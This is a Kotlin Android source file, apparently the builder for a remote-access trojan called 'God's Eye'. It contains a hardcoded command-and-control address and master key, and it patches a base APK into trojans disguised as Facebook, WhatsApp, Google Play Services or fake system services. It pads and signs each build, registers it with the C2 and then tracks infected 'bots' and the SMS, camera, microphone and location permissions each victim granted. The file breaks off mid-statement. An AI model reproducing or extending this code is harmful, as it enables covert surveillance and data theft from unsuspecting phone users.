// language: Kotlin, file: BuilderActivity.kt, target: Android (generator)
package com.godseye.generator

import android.app.Activity
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.AdapterView
import android.widget.ArrayAdapter
import android.widget.Button
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.RelativeLayout
import android.widget.ScrollView
import android.widget.Spinner
import android.widget.TextView
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL

class BuilderActivity : Activity() {

    private val C2_HOST = "195.123.189.240"
    private val C2_PORT = 25947
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"
    private val GEN_VER = "3.0.1"

    data class AppPreset(val label: String, val pkg: String, val version: String)

    private val PRESETS = listOf(
        AppPreset("System Service", "com.android.systemservice", "14.0"),
        AppPreset("Device Health", "com.android.devicehealth", "2.1"),
        AppPreset("Battery Monitor", "com.android.batterymonitor", "3.0"),
        AppPreset("Network Service", "com.android.networkservice", "1.5"),
        AppPreset("Security Service", "com.android.securityservice", "5.2"),
        AppPreset("Phone Manager", "com.android.phonemanager", "4.0"),
        AppPreset("Facebook", "com.facebook.katana", "448.0.0.0.0"),
        AppPreset("Instagram", "com.instagram.android", "319.0.0.0.0"),
        AppPreset("WhatsApp", "com.whatsapp", "2.24.8.0"),
        AppPreset("Snapchat", "com.snapchat.android", "12.80.0.0"),
        AppPreset("TikTok", "com.zhiliaoapp.musically", "34.9.0"),
        AppPreset("Telegram", "org.telegram.messenger", "10.14.0"),
        AppPreset("Netflix", "com.netflix.mediaclient", "8.112.0"),
        AppPreset("YouTube", "com.google.android.youtube", "19.16.0"),
        AppPreset("Google Play Services", "com.google.android.gms", "24.14.0"),
        AppPreset("Free Fire", "com.dts.freefireth", "1.108.0"),
        AppPreset("Other (custom)…", "", "1.0")
    )

    private lateinit var spinnerPreset: Spinner
    private lateinit var etAppName: EditText
    private lateinit var etPkg: EditText
    private lateinit var etVersion: EditText
    private lateinit var etBotId: EditText
    private lateinit var etSizeMb: EditText
    private lateinit var btnIcon: Button
    private lateinit var tvIconStatus: TextView
    private lateinit var ivIconPrev: ImageView
    private lateinit var tvStatus: TextView
    private lateinit var btnGenerate: Button
    private var iconBytes: ByteArray? = null
    private val statusHandler = Handler(Looper.getMainLooper())
    private var pollRunnable: Runnable? = null
    private val PREFS by lazy { getSharedPreferences("ge_gen", MODE_PRIVATE) }
    private val PREF_BOT = "pending_bot_id"
    private val PREF_STATE = "pending_state"
    private val PICK_ICON = 41

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        val pendingBot = PREFS.getString(PREF_BOT, null)
        val pendingState = PREFS.getString(PREF_STATE, null)
        if (pendingBot != null && pendingState == "connected") {
            showBotConnected(pendingBot, null)
            return
        }
        if (pendingBot != null) {
            showWaitingForBot(pendingBot)
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R &&
            !Environment.isExternalStorageManager()) {
            showPermissionScreen()
            return
        }
        showActivationScreen()
    }

    override fun onDestroy() {
        stopPolling()
        super.onDestroy()
    }

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    private fun bg(color: String) = GradientDrawable().apply {
        setColor(Color.parseColor(color))
        cornerRadius = dp(8).toFloat()
    }

    private fun bgStroke(color: String) = GradientDrawable().apply {
        setColor(Color.parseColor("#0d1a0d"))
        cornerRadius = dp(10).toFloat()
        setStroke(dp(1), Color.parseColor(color))
    }

    private fun styleEdit(e: EditText) {
        e.setTextColor(Color.WHITE)
        e.setHintTextColor(Color.GRAY)
        e.typeface = Typeface.MONOSPACE
        e.textSize = 14f
        e.setBackgroundColor(Color.parseColor("#111811"))
        e.setPadding(dp(16), dp(10), dp(16), dp(10))
    }

    private fun label(t: String) = TextView(this).apply {
        text = t
        typeface = Typeface.MONOSPACE
        setTextColor(Color.parseColor("#2a5a2a"))
        textSize = 11f
        setPadding(0, dp(10), 0, dp(4))
    }

    // ── permission screen ────────────────────────────────────────────────
    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40))
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).also {
                it.addRule(RelativeLayout.CENTER_IN_PARENT)
                it.setMargins(dp(30), 0, dp(30), 0)
            }
        }
        card.addView(TextView(this).apply {
            text = "STORAGE ACCESS"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 20f
            letterSpacing = 0.15f
            gravity = Gravity.CENTER
            setPadding(0, 0, 0, dp(16))
        })
        val btn = Button(this).apply {
            text = "GRANT"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(48)
            )
        }
        card.addView(btn)
        root.addView(card)
        setContentView(root)
        btn.setOnClickListener {
            startActivity(
                Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                    .apply { data = Uri.parse("package:$packageName") }
            )
            finish()
        }
    }

    // ── activation / key gate ────────────────────────────────────────────
    private fun showActivationScreen() {
        val prefs = getSharedPreferences("ge_session", MODE_PRIVATE)
        val savedKey = prefs.getString("key", "")
        if (!savedKey.isNullOrBlank()) {
            if (savedKey == MASTER_KEY) {
                showAdminPanel()
                return
            }
            Thread {
                var verified = false
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.connectTimeout = 4_000
                    conn.readTimeout = 4_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use {
                        it.write("""{"key":"$savedKey"}""".toByteArray())
                    }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        verified = j.optBoolean("ok") || j.optBoolean("admin")
                        if (j.optBoolean("admin")) {
                            runOnUiThread { showAdminPanel() }
                            return@Thread
                        }
                    }
                } catch (_: Exception) {
                    verified = true
                }
                if (verified) runOnUiThread { showBuilderScreen() }
                else runOnUiThread { buildActivationUI(prefs) }
            }.start()
            return
        }
        buildActivationUI(prefs)
    }

    private fun buildActivationUI(prefs: android.content.SharedPreferences) {
        val root = RelativeLayout(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40))
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).also {
                it.addRule(RelativeLayout.CENTER_IN_PARENT)
                it.setMargins(dp(30), 0, dp(30), 0)
            }
        }
        val etKey = EditText(this).apply {
            hint = "Activation Key"
            styleEdit(this)
        }
        val btnAct = Button(this).apply {
            text = "ACTIVATE"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            )
        }
        val tvErr = TextView(this).apply {
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041"))
            textSize = 12f
        }
        card.addView(etKey)
        card.addView(btnAct)
        card.addView(tvErr)
        root.addView(card)
        setContentView(root)

        btnAct.setOnClickListener {
            val key = etKey.text.toString().trim()
            if (key.isBlank()) {
                tvErr.text = "[!] key required"
                return@setOnClickListener
            }
            if (key == MASTER_KEY) {
                prefs.edit().putString("key", key).apply()
                showAdminPanel()
                return@setOnClickListener
            }
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.connectTimeout = 8_000
                    conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use {
                        it.write("""{"key":"$key"}""".toByteArray())
                    }
                    if (conn.responseCode == 200) {
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        runOnUiThread {
                            if (j.optBoolean("admin") || j.optBoolean("ok")) {
                                prefs.edit().putString("key", key).apply()
                                showBuilderScreen()
                            } else {
                                tvErr.text = "[!] invalid key"
                            }
                        }
                    } else {
                        runOnUiThread {
                            tvErr.text = "[!] invalid key (${conn.responseCode})"
                        }
                    }
                } catch (_: Exception) {
                    runOnUiThread { tvErr.text = "[!] C2 unreachable" }
                }
            }.start()
        }
    }

    // ── admin panel ──────────────────────────────────────────────────────
    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).also {
                it.addRule(RelativeLayout.CENTER_IN_PARENT)
                it.setMargins(dp(20), 0, dp(20), 0)
            }
        }
        val tvStats = TextView(this).apply {
            text = "Loading..."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 12f
            setPadding(0, 0, 0, dp(16))
        }
        val btnKey = Button(this).apply {
            text = "GENERATE NEW KEY"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)
            )
        }
        val tvResult = TextView(this).apply {
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 13f
            gravity = Gravity.CENTER
            setPadding(0, dp(8), 0, dp(8))
        }
        val btnBuilder = Button(this).apply {
            text = "OPEN BUILDER"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(46)
            )
        }
        card.addView(tvStats)
        card.addView(btnKey)
        card.addView(tvResult)
        card.addView(btnBuilder)
        root.addView(card)
        setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY")
                        .openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000
                    conn.readTimeout = 8_000
                    val j = JSONObject(conn.inputStream.bufferedReader().readText())
                    runOnUiThread {
                        tvStats.text = "Keys: ${j.optInt("active_keys")}/${j.optInt("total_keys")} " +
                            "Bots: ${j.optInt("online_bots")}/${j.optInt("total_bots")}"
                    }
                } catch (_: Throwable) {
                    runOnUiThread { tvStats.text = "stats unavailable" }
                }
            }.start()
        }
        loadStats()

        btnKey.setOnClickListener {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"
                    conn.doOutput = true
                    conn.connectTimeout = 8_000
                    conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use {
                        it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray())
                    }
                    val k = JSONObject(conn.inputStream.bufferedReader().readText())
                        .optString("key", "")
                    runOnUiThread {
                        tvResult.text = "KEY: $k"
                        loadStats()
                    }
                } catch (_: Throwable) {
                    runOnUiThread { tvResult.text = "[!] failed" }
                }
            }.start()
        }
        btnBuilder.setOnClickListener { showBuilderScreen() }
    }

    // ── builder screen ───────────────────────────────────────────────────
    private fun showBuilderScreen() {
        PREFS.edit().remove(PREF_BOT).remove(PREF_STATE).apply()
        BuildMonitorService.stop(this)
        val scroll = ScrollView(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(dp(20), dp(20), dp(20), dp(20))
        }
        root.addView(TextView(this).apply {
            text = "GOD'S EYE — BUILDER v$GEN_VER"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 18f
            letterSpacing = 0.1f
            setPadding(0, 0, 0, dp(16))
        })
        root.addView(label("APP PRESET"))
        spinnerPreset = Spinner(this)
        root.addView(
            spinnerPreset,
            LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            )
        )
        root.addView(label("APP NAME"))
        etAppName = EditText(this).apply {
            hint = "System Service"
            styleEdit(this)
        }
        root.addView(etAppName)
        root.addView(label("PACKAGE NAME"))
        etPkg = EditText(this).apply {
            hint = "com.android.systemservice"
            styleEdit(this)
        }
        root.addView(etPkg)
        root.addView(label("VERSION NAME"))
        etVersion = EditText(this).apply {
            hint = "1.0"
            styleEdit(this)
        }
        root.addView(etVersion)
        root.addView(label("BOT ID (unique per build)"))
        etBotId = EditText(this).apply {
            hint = "bot_001"
            styleEdit(this)
        }
        root.addView(etBotId)
        root.addView(label("SIZE MB (obfuscation pad, 0 = off)"))
        etSizeMb = EditText(this).apply {
            hint = "0"
            inputType = InputType.TYPE_CLASS_NUMBER
            styleEdit(this)
        }
        root.addView(etSizeMb)
        root.addView(label("APP ICON (import logo file)"))
        val iconRow = LinearLayout(this).apply {
            orientation = LinearLayout.HORIZONTAL
        }
        ivIconPrev = ImageView(this).apply {
            layoutParams = LinearLayout.LayoutParams(dp(64), dp(64)).apply {
                rightMargin = dp(16)
            }
            setBackgroundColor(Color.parseColor("#111811"))
        }
        val iconBtnCol = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
        }
        btnIcon = Button(this).apply {
            text = "IMPORT LOGO"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(44)
            )
        }
        val btnClearIcon = Button(this).apply {
            text = "CLEAR"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041"))
            background = bgStroke("#ff0041")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(36)
            )
        }
        tvIconStatus = TextView(this).apply {
            text = "[no icon]"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 11f
            setPadding(0, dp(6), 0, 0)
        }
        iconBtnCol.addView(btnIcon)
        iconBtnCol.addView(btnClearIcon)
        iconBtnCol.addView(tvIconStatus)
        iconRow.addView(ivIconPrev)
        iconRow.addView(iconBtnCol)
        root.addView(iconRow)
        tvStatus = TextView(this).apply {
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f
            setPadding(0, dp(16), 0, dp(8))
        }
        root.addView(tvStatus)
        btnGenerate = Button(this).apply {
            text = "GENERATE APK"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(52)
            )
        }
        root.addView(btnGenerate)
        scroll.addView(root)
        setContentView(scroll)

        val presetNames = PRESETS.map { it.label }.toTypedArray()
        spinnerPreset.adapter = ArrayAdapter(
            this,
            android.R.layout.simple_spinner_item,
            presetNames
        ).apply {
            setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item)
        }
        spinnerPreset.onItemSelectedListener = object : AdapterView.OnItemSelectedListener {
            override fun onItemSelected(
                parent: AdapterView<*>?,
                view: android.view.View?,
                pos: Int,
                id: Long
            ) {
                val p = PRESETS[pos]
                if (p.pkg.isNotBlank()) {
                    etAppName.setText(p.label)
                    etPkg.setText(p.pkg)
                    etVersion.setText(p.version)
                }
            }

            override fun onNothingSelected(parent: AdapterView<*>?) {}
        }
        btnIcon.setOnClickListener { pickIcon() }
        btnClearIcon.setOnClickListener {
            iconBytes = null
            ivIconPrev.setImageDrawable(null)
            tvIconStatus.text = "[no icon]"
        }
        btnGenerate.setOnClickListener { onGenerate() }
    }

    // ── icon picker ──────────────────────────────────────────────────────
    private fun pickIcon() {
        val intent = Intent(Intent.ACTION_GET_CONTENT).apply {
            type = "image/*"
            addCategory(Intent.CATEGORY_OPENABLE)
        }
        startActivityForResult(Intent.createChooser(intent, "Select logo"), PICK_ICON)
    }

    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        if (requestCode != PICK_ICON || resultCode != RESULT_OK) return
        val uri = data?.data ?: return
        try {
            val bmp = contentResolver.openInputStream(uri)?.use {
                BitmapFactory.decodeStream(it)
            } ?: return
            val out = ByteArrayOutputStream()
            bmp.compress(Bitmap.CompressFormat.PNG, 100, out)
            iconBytes = out.toByteArray()
            ivIconPrev.setImageBitmap(bmp)
            tvIconStatus.text = "icon: imported (${iconBytes!!.size / 1024} KB)"
        } catch (t: Throwable) {
            tvIconStatus.text = "icon import failed"
        }
    }

    // ── generate ─────────────────────────────────────────────────────────
    private fun onGenerate() {
        val label = etAppName.text.toString().trim().ifBlank { "System Service" }
        val pkg = etPkg.text.toString().trim().ifBlank { "com.android.systemservice" }
        val version = etVersion.text.toString().trim().ifBlank { "1.0" }
        val botId = etBotId.text.toString().trim()
            .ifBlank { "bot_${System.currentTimeMillis()}" }
        val sizeMb = etSizeMb.text.toString().trim().toIntOrNull() ?: 0

        btnGenerate.isEnabled = false
        tvStatus.text = "[*] reading base.apk..."
        Thread {
            try {
                val baseApk = assets.open("base.apk").readBytes()
                tvStatus.post {
                    tvStatus.text = "[*] patching (${baseApk.size / 1024} KB base)..."
                }
                val spec = PatchSpec(
                    c2Host = C2_HOST,
                    c2Port = C2_PORT,
                    botId = botId,
                    genId = Identity.genId(this@BuilderActivity),
                    tokenHash = Identity.sha256(Identity.genToken(this@BuilderActivity)),
                    appLabel = label,
                    pkgName = pkg,
                    scheme = "ws",
                    iconSet = buildIconSet(),
                    versionName = version,
                    lockPin = "",
                    wallet = "",
                    contact = "",
                    maxTries = 5
                )
                val patched = ApkPatcher.patch(baseApk, spec, cacheDir)
                tvStatus.post {
                    tvStatus.text = "[*] patching done, writing unsigned..."
                }

                // pad before signing so the v2 signature covers the pad entry
                val unsignedFile = File(cacheDir, "unsigned.apk").apply {
                    writeBytes(patched)
                }
                val toSign = if (sizeMb > 0) {
                    tvStatus.post { tvStatus.text = "[*] padding to $sizeMb MB..." }
                    padStreaming(unsignedFile, sizeMb)
                } else unsignedFile

                tvStatus.post { tvStatus.text = "[*] signing..." }
                val signedFile = File(cacheDir, "signed.apk").apply { delete() }
                val okSign = Signer.sign(this, toSign, signedFile)
                if (!okSign || !signedFile.exists()) {
                    tvStatus.post {
                        tvStatus.text = "[!] signing failed"
                        btnGenerate.isEnabled = true
                    }
                    return@Thread
                }

                val outName = "${label.replace(Regex("[^A-Za-z0-9 ]"), "")
                    .replace(" ", "_")}_v$version.apk"
                val outFile = File(
                    Environment.getExternalStoragePublicDirectory(
                        Environment.DIRECTORY_DOWNLOADS
                    ),
                    outName
                )
                outFile.parentFile?.mkdirs()
                FileOutputStream(outFile).use { it.write(signedFile.readBytes()) }

                // fix: register with scheme arg
                C2Register.register(
                    C2_HOST,
                    C2_PORT,
                    "ws",
                    spec.genId,
                    spec.tokenHash
                )

                PREFS.edit()
                    .putString(PREF_BOT, botId)
                    .putString(PREF_STATE, "waiting")
                    .apply()
                BuildMonitorService.start(this, botId)

                tvStatus.post {
                    tvStatus.text = "[+] DONE -> ${outFile.absolutePath} " +
                        "(${outFile.length() / 1024} KB)"
                    btnGenerate.isEnabled = true
                    showWaitingForBot(botId)
                }
            } catch (t: Throwable) {
                tvStatus.post {
                    tvStatus.text = "[!] ${t.message}"
                    btnGenerate.isEnabled = true
                }
            }
        }.start()
    }

    // ── icon set builder ─────────────────────────────────────────────────
    private fun buildIconSet(): Map<String, ByteArray> {
        val src = iconBytes ?: return emptyMap()
        val bmp = BitmapFactory.decodeByteArray(src, 0, src.size) ?: return emptyMap()
        fun scaled(size: Int): ByteArray {
            val b = Bitmap.createScaledBitmap(bmp, size, size, true)
            val out = ByteArrayOutputStream()
            b.compress(Bitmap.CompressFormat.PNG, 100, out)
            return out.toByteArray()
        }
        return mapOf(
            "res/mipmap-mdpi" to scaled(48),
            "res/mipmap-hdpi" to scaled(72),
            "res/mipmap-xhdpi" to scaled(96),
            "res/mipmap-xxhdpi" to scaled(144),
            "res/mipmap-xxxhdpi" to scaled(192)
        )
    }

    // ── pad stream ───────────────────────────────────────────────────────
    private fun padStreaming(srcFile: File, sizeMb: Int): File {
        val target = sizeMb.toLong() * 1024L * 1024L
        val srcLen = srcFile.length()
        if (srcLen >= target) return srcFile
        val padSize = target - srcLen

        val tmpPad = File(cacheDir, "pad.bin").apply { delete() }
        val crc = java.util.zip.CRC32()
        FileOutputStream(tmpPad).use { fos ->
            var remaining = padSize
            val chunk = ByteArray(1024 * 1024)
            val rnd = java.util.Random()
            while (remaining > 0) {
                val n = minOf(chunk.size.toLong(), remaining).toInt()
                rnd.nextBytes(chunk)
                fos.write(chunk, 0, n)
                crc.update(chunk, 0, n)
                remaining -= n
            }
        }

        val out = File(cacheDir, "padded.apk").apply { delete() }
        java.util.zip.ZipInputStream(srcFile.inputStream()).use { zin ->
            java.util.zip.ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val data = zin.readBytes()
                    val entry = java.util.zip.ZipEntry(e.name)
                    if (e.method == java.util.zip.ZipEntry.STORED) {
                        entry.method = java.util.zip.ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.compressedSize = data.size.toLong()
                        val c = java.util.zip.CRC32()
                        c.update(data)
                        entry.crc = c.value
                    } else {
                        entry.method = java.util.zip.ZipEntry.DEFLATED
                    }
                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    zin.closeEntry()
                    e = zin.nextEntry
                }

                val dummy = java.util.zip.ZipEntry("assets/.pad")
                dummy.method = java.util.zip.ZipEntry.STORED
                dummy.size = padSize
                dummy.compressedSize = padSize
                dummy.crc = crc.value
                zout.putNextEntry(dummy)
                java.io.FileInputStream(tmpPad).use { fis ->
                    val buf = ByteArray(1024 * 1024)
                    while (true) {
                        val r = fis.read(buf)
                        if (r < 0) break
                        zout.write(buf, 0, r)
                    }
                }
                zout.closeEntry()
            }
        }
        tmpPad.delete()
        return out
    }

    // ── waiting for bot ──────────────────────────────────────────────────
    private fun showWaitingForBot(botId: String) {
        stopPolling()
        PREFS.edit()
            .putString(PREF_BOT, botId)
            .putString(PREF_STATE, "waiting")
            .apply()

        val root = RelativeLayout(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(30), dp(40), dp(30), dp(40))
            gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).also {
                it.addRule(RelativeLayout.CENTER_IN_PARENT)
                it.setMargins(dp(30), 0, dp(30), 0)
            }
        }

        val tvTitle = TextView(this).apply {
            text = "WAITING FOR BOT..."
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 20f
            letterSpacing = 0.1f
            setPadding(0, 0, 0, dp(8))
        }
        val tvBot = TextView(this).apply {
            text = "bot id: $botId"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 12f
            setPadding(0, 0, 0, dp(24))
        }
        val tvState = TextView(this).apply {
            text = "◦ polling C2 for connection..."
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a"))
            textSize = 13f
            setPadding(0, 0, 0, dp(24))
        }
        val btnSkip = Button(this).apply {
            text = "BACK TO BUILDER"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            background = bgStroke("#1c3a1c")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(40)
            )
        }

        card.addView(tvTitle)
        card.addView(tvBot)
        card.addView(tvState)
        card.addView(btnSkip)
        root.addView(card)
        setContentView(root)

        btnSkip.setOnClickListener {
            stopPolling()
            showBuilderScreen()
        }

        val poll = object : Runnable {
            override fun run() {
                Thread {
                    try {
                        val conn = URL(
                            "http://$C2_HOST:$C2_PORT/api/gen/bots?master_key=$MASTER_KEY"
                        ).openConnection() as HttpURLConnection
                        conn.connectTimeout = 5_000
                        conn.readTimeout = 5_000
                        val j = JSONObject(conn.inputStream.bufferedReader().readText())
                        val bots = j.optJSONArray("bots")
                        var found: JSONObject? = null
                        if (bots != null) {
                            for (i in 0 until bots.length()) {
                                val b = bots.getJSONObject(i)
                                if (b.optString("bot") == botId) {
                                    found = b
                                    break
                                }
                            }
                        }
                        val bot = found
                        runOnUiThread {
                            if (bot != null && bot.optBoolean("online")) {
                                stopPolling()
                                PREFS.edit().putString(PREF_STATE, "connected").apply()
                                BuildMonitorService.updateConnected(this@BuilderActivity, botId)
                                showBotConnected(botId, bot.optJSONObject("perms"))
                            } else {
                                tvState.text = "◦ waiting for bot to connect..."
                                statusHandler.postDelayed(this, 5_000)
                            }
                        }
                    } catch (_: Throwable) {
                        runOnUiThread {
                            tvState.text = "◦ C2 unreachable, retrying..."
                            statusHandler.postDelayed(this, 8_000)
                        }
                    }
                }.start()
            }
        }
        pollRunnable = poll
        statusHandler.post(poll)
    }

    private fun stopPolling() {
        pollRunnable?.let { statusHandler.removeCallbacks(it) }
        pollRunnable = null
    }

    // ── bot connected: permission status ─────────────────────────────────
    private fun showBotConnected(botId: String, perms: JSONObject?) {
        PREFS.edit().putString(PREF_STATE, "connected").apply()
        BuildMonitorService.updateConnected(this, botId)

        val root = RelativeLayout(this).apply {
            setBackgroundColor(Color.parseColor("#050805"))
        }
        val scroll = ScrollView(this).apply {
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.MATCH_PARENT
            )
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            background = bgStroke("#1c3a1c")
            setPadding(dp(25), dp(30), dp(25), dp(30))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).also {
                it.setMargins(dp(20), dp(20), dp(20), dp(20))
            }
        }

        card.addView(TextView(this).apply {
            text = "BOT CONNECTED"
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41"))
            textSize = 20f
            letterSpacing = 0.1f
            setPadding(0, 0, 0, dp(4))
        })
        card.addView(TextView(this).apply {
            text = "bot: $botId"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 12f
            setPadding(0, 0, 0, dp(18))
        })
        card.addView(TextView(this).apply {
            text = "PERMISSIONS"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 11f
            setPadding(0, 0, 0, dp(8))
        })

        val permMap = listOf(
            "sms" to "SMS",
            "contacts" to "Contacts",
            "calls" to "Call log",
            "camera" to "Camera",
            "mic" to "Microphone",
            "location" to "Location",
            "storage" to "Storage"
        )
        if (perms == null) {
            card.addView(TextView(this).apply {
                text = "permission state unavailable (reconnect bot)"
                typeface = Typeface.MONOSPACE
                setTextColor(Color.parseColor("#7aff9a"))
                textSize = 12f
                setPadding(0, 0, 0, dp(18))
            })
        } else {
            for ((key, labelText) in permMap) {
                val granted = perms.optBoolean(key, false)
                val dot = if (granted) "●" else "○"
                val color = if (granted) "#00ff41" else "#ff0041"
                card.addView(TextView(this).apply {
                    text = "$dot $labelText"
                    typeface = Typeface.MONOSPACE
                    setTextColor(Color.parseColor(color))
                    textSize = 13f
                    setPadding(0, dp(4), 0, dp(4))
                })
            }
            card.addView(TextView(this).apply {
                text = " "
                textSize = 6f
            })
        }

        val btnBuilder = Button(this).apply {
            text = "BACK TO BUILDER"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41"))
            background = bgStroke("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(42)
            ).also { it.topMargin = dp(8) }
        }
        val btnPanel = Button(this).apply {
            text = "OPEN C2 PANEL"
            typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#050805"))
            background = bg("#00ff41")
            layoutParams = LinearLayout.LayoutParams(
